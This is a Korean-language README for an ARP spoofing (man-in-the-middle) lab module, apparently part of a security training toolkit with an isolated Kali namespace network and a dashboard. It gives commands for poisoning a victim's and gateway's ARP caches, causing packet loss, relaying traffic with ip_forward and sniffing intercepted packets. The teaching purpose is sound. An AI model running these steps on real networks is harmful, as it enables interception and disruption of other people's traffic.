# arp_spoofing — ARP 스푸핑(중간자, MITM)

LAN 에서 **ARP 에 인증이 없다**는 점을 악용한다. 피해자에게는 "게이트웨이 =
공격자 MAC", 게이트웨이에는 "피해자 = 공격자 MAC" 이라고 위조 ARP 를 반복
주입하면, 둘 사이 트래픽이 공격자를 거쳐 흐른다(MITM). `ip_forward` 를 켜 두므로
피해자는 인터넷이 그대로 되는 것처럼 보인다.

**핵심 도구:** `arpspoof` (dsniff)

## 동작 개요

```
피해자 ─(원래)─▶ 게이트웨이
   │  위조 ARP: "게이트웨이는 나(공격자)"
   ▼
피해자 ──▶ 공격자 ──중계──▶ 게이트웨이 ──▶ 인터넷
           ▲ 위조 ARP: "피해자는 나(공격자)"
```

## 요구 도구

`dsniff`(arpspoof), `ip`. `sudo bash et_check_deps.sh` 로 점검/설치.

## 실행

```bash
# 피해자 IP 만 주면 게이트웨이/인터페이스는 기본 라우트에서 자동 감지
sudo ARP_TARGET=192.168.10.24 bash arp_spoofing/et_arp_spoof.sh

# 전부 지정
sudo ARP_TARGET=192.168.10.24 ARP_GATEWAY=192.168.10.1 ARP_IFACE=eth0 \
     bash arp_spoofing/et_arp_spoof.sh
```

| env | 기본값 | 설명 |
|---|---|---|
| `ARP_TARGET` | (필수) | 피해자 IP |
| `ARP_GATEWAY` | 기본 라우트 게이트웨이 | 게이트웨이 IP |
| `ARP_IFACE` | `interface` > 기본 라우트 NIC | 공격 인터페이스 |

종료는 **Ctrl+C**(또는 `stop`). arpspoof 가 정상 ARP 를 재전송해 피해자/게이트웨이
ARP 테이블을 복구하고, `ip_forward` 도 원래 값으로 되돌린다.

중계되는 트래픽 확인 예:
```bash
sudo tcpdump -i <ARP_IFACE> host <ARP_TARGET>
```

## Kali VM 내부 가상 실습망

[`practice/arp_network.py`](../practice/arp_network.py)는 Kali VM 한 대 안에
별도의 네트워크 네임스페이스 네 개(`client`, `attacker`, `gateway`, `server`)를
만든다. 단말(`client0`)과 공격자(`atk0`)는 게이트웨이 내부 브리지(`br-lan`)에
함께 연결되어 동일한 L2 브로드캐스트 도메인을 공유하며, 서버 구간(`server0` ↔
`server-lan0`)은 point-to-point로 분리된다. 모든 가상 링크는 Kali의 외부
업링크와 완전히 격리된다.

```text
[client]                 [gateway]                      [server]
 client0 ---veth--- cl-br ─┐
                           ├─ br-lan (192.0.2.1/24)
 [attacker]                │
  atk0 ---veth--- atk-br ──┘
                      server-lan0 ---veth--- server0    [server]
```

| 역할 | 네임스페이스(기본) | 인터페이스 | IPv4 주소 |
| --- | --- | --- | --- |
| 가상 단말 | `wfsat-client` | `client0` | `192.0.2.2/24` |
| 가상 공격자 | `wfsat-attacker` | `atk0` | `192.0.2.3/24` |
| 가상 게이트웨이 | `wfsat-gateway` | `br-lan` (`cl-br`, `atk-br`) | `192.0.2.1/24` |
| 가상 게이트웨이 | `wfsat-gateway` | `server-lan0` | `198.51.100.1/24` |
| 테스트 서버 | `wfsat-server` | `server0` | `198.51.100.2/24` |

게이트웨이가 두 서브넷 사이에서 IPv4 패킷을 전달한다. 단말·공격자에는 서버
서브넷 경로를, 서버에는 단말 서브넷 경로를 추가하며, 공격자 네임스페이스는
MITM 중계 시 불필요한 ICMP Redirect를 막도록 `send_redirects=0`으로 설정한다.
네임스페이스 이름은 기본적으로 `wfsat-*`로 고정되어 매번 복사할 필요가 없으며,
별도 이름이 필요하면 `--prefix <이름>`으로 바꿀 수 있다.

### 빠른 실행 (2줄, 대시보드 자동 연동)

`ip`, `sysctl`, `tshark`가 설치된 Kali VM 프로젝트 루트에서 실행한다.

```bash
# 터미널 1: 가상망 + 2초 자동 ping + tshark 캡처 (대시보드 실습 탭 실시간 연동)
sudo python3 -m practice.arp_network

# 터미널 2: 양방향 ARP 스푸핑 + ip_forward 일괄 실행 (종료: Ctrl+C)
sudo python3 -m practice.arp_network --attack
```

### 세분화 단계별 실습 (8단계 — DoS → MITM → 복구 체험)

ARP 스푸핑의 각 단계를 직접 분리해 체험할 때 사용한다. 모든 단계는 대시보드
**ARP 스푸핑 → 실습** 탭에도 실시간으로 반영된다.

1. **가상망 시작 (수동 트래픽 모드)** — 터미널 1:
   ```bash
   sudo python3 -m practice.arp_network --no-ping
   ```
2. **정상 통신 확인 (`TTL 63`)** — 터미널 2:
   ```bash
   sudo python3 -m practice.arp_network --ping 3
   ```
3. **공격 전 MAC·ARP 테이블 확인** — 터미널 2:
   ```bash
   sudo python3 -m practice.arp_network --status
   ```
4. **공격자 LAN ARP 탐색 (대상 MAC 수집)** — 터미널 2:
   ```bash
   sudo python3 -m practice.arp_network --scan
   ```
5. **`ip_forward=0` 상태로 ARP 위조만 주입 (통신 단절/DoS 체험)** — 터미널 3:
   ```bash
   sudo python3 -m practice.arp_network --poison both
   ```
   *(터미널 2에서 `sudo python3 -m practice.arp_network --ping 3`을 실행하면 패킷이 공격자에서 버려져 100% 손실된다. `--poison client`로 단방향 스푸핑만 비교할 수도 있다.)*
6. **공격자 `ip_forward=1` 활성화 (MITM 중계 전환, `TTL 63 → 62`)** — 터미널 2:
   ```bash
   sudo python3 -m practice.arp_network --forward on
   sudo python3 -m practice.arp_network --ping 3
   sudo python3 -m practice.arp_network --status
   ```
   *(통신이 다시 살아나면서 `ttl=62`로 1 감소하고, 양쪽 ARP 테이블이 `atk0` MAC으로 오염된 것을 확인한다.)*
7. **공격자(`atk0`)에서 가로채는 패킷 직접 감청** — 터미널 2:
   ```bash
   sudo python3 -m practice.arp_network --ping 5 &
   sudo python3 -m practice.arp_network --sniff 10
   ```
8. **공격 중단 → 정상 ARP·`TTL 63` 복구 확인 및 가상망 종료**:
   - 터미널 3(`--poison`)에서 **Ctrl+C** → 정상 ARP 재전송으로 캐시 복구
   - 터미널 2에서 복구 확인:
     ```bash
     sudo python3 -m practice.arp_network --forward off
     sudo python3 -m practice.arp_network --status
     sudo python3 -m practice.arp_network --ping 3
     ```
   - 터미널 1에서 **Ctrl+C** → 4개 네임스페이스 정리 (`--cleanup`으로 잔여 정리 가능)

## 게이트웨이 IP–MAC 매핑 비교

**ARP 스푸핑 → 학습**에서 시간과 ARP Reply 번호를 따라 게이트웨이 IP에 보고된 MAC을 확인한다. 정상 구간에서는 기준 MAC이 유지되고, 의심 구간에서는 같은 IP에 두 MAC이 번갈아 관측된다. 표의 값은 각 프레임에서 보고된 주소다. 기기가 실제로 사용한 MAC은 기기의 ARP 테이블이나 연결 자료에서 별도로 확인한다.

## 대시보드 연동

`et_logger.sh` 로 `attack_start` · `client_connected`(피해자) · `attack_stop` 을
기록해 실습 탭 상태/이벤트 카드에 표시된다.

> ⚠️ 본인이 소유하거나 명시적으로 허가받은 격리된 실습 환경에서만 사용할 것.
